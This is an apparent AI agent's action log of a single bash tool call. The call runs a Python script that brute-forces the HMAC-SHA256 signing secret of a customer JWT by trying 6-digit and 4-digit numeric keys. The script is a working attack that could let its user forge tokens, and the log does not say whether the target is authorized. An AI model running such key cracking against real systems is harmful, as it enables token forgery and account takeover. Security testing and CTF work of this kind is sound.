# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\n# generate numeric combos: 1-8 digits (up to 1e8) too many; try 4-7 digit pins and years\nimport itertools\nn=0\nfound=None\n# 6-digit pins first (most common)\nfor i in range(1000000):\n    k=str(i).encode()\n    n+=1\n    if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n        found=k; break\nprint('6-digit attempts',n,'found',found)\nif not found:\n    for i in range(0,10000):\n        k=str(i).encode(); n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    print('4-digit done, attempts',n,'found',found)\nEOF","timeout":600},"identifier":"jwt_key_numeric_pins"}
```

